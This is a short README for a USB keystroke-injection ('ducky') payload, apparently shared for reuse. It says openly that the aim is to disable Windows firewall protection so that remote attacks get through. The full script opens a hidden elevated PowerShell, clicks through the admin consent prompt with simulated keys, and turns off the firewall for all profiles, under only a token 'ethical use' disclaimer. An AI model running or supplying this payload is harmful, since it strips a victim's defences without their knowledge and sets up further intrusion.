# Disable Windows Firewall:
### /!\ ETHICAL USE ONLY: I am not responsible in any way for the use you make of this payload. Make sure to only use this on someone if you have their permission, or use on your own devices.

This was made for relatively fast devices. If you intend to use this on slower machines, feel free to tweak it by increasing the delay between entries.
### Use:

The purpose of this ducky script is to disable Windows Defender's default firewall system. It does not disable Threat Protection, but facilitates remote attacks who might otherwise have been blocked by the firewall.

### Ducky code:
<pre><code>
REM Author: Guereak
REM /!\ ETHICAL USE ONLY
REM Disable Windows Firewall
DELAY 300
GUI r
DELAY 100
STRING powershell -w hidden start-process powershell -verb runas
DELAY 100
ENTER
DELAY 2000
LEFT_ARROW
DELAY 100
ENTER
DELAY 300
STRING netsh advfirewall set allprofiles state off
DELAY 100
ENTER
DELAY 200
STRING exit
DELAY 100
ENTER
</pre></code>